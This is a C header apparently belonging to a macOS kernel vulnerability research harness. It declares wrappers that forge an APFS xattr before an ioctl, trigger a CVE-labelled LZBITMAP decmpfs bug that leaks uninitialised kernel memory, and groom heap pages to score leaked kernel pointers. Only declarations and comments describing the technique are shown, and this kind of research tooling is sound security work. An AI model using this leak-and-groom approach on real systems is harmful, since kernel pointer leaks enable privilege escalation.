#ifndef APFSREP_H
#define APFSREP_H

#include <stddef.h>
#include <stdint.h>
#include <sys/types.h>

/// libproc's csops(2) is not exported through the Swift Darwin overlay.
int csops(pid_t pid, unsigned int ops, void *useraddr, unsigned int usersize);

/// fcntl(2) is variadic and unusable from Swift; fixed-arity wrapper.
int spby_fcntl(int fd, int cmd, void *arg);

/// Issue the APFS spec_telemetry ioctl (0xc0f84a7e) against `path` after
/// writing a forged residency reason into the spec_telemetry xattr.
/// Returns the ioctl result; formats a short report into `out`.
int apfsrep_run(const char *path, uint16_t reason, int32_t sub,
                char *out, size_t outlen);

/// CVE-2026-113910: forge an LZBITMAP decmpfs stream whose copy period is 0,
/// force a decode, and report how much uninitialised kernel memory came back.
/// Returns the total nonzero-byte count across loops.
int lzleak_run(int loops, char *out, size_t outlen);

/// Leak-quality groomers: churn one page source, decode, and score the
/// recovered pages (text/heap pointers in the kernel window, marker hits).
/// `mode` names the arm, `churn` the objects per loop.  Returns a score sum.
int lzgroom_run(const char *mode, int churn, int loops, char *out, size_t outlen);

/// One call per groomer arm; prints ok/FAIL + errno so an arm that cannot run
/// is never mistaken for an arm that ran and found nothing.
int lzgroom_probe(char *out, size_t outlen);

#endif /* APFSREP_H */

int apfsuc_run(uint16_t reason, char *out, size_t outlen);


int rtgw_run(int alen, int nlen, int mtype, int addrs, int socktype, char *out, size_t outlen);
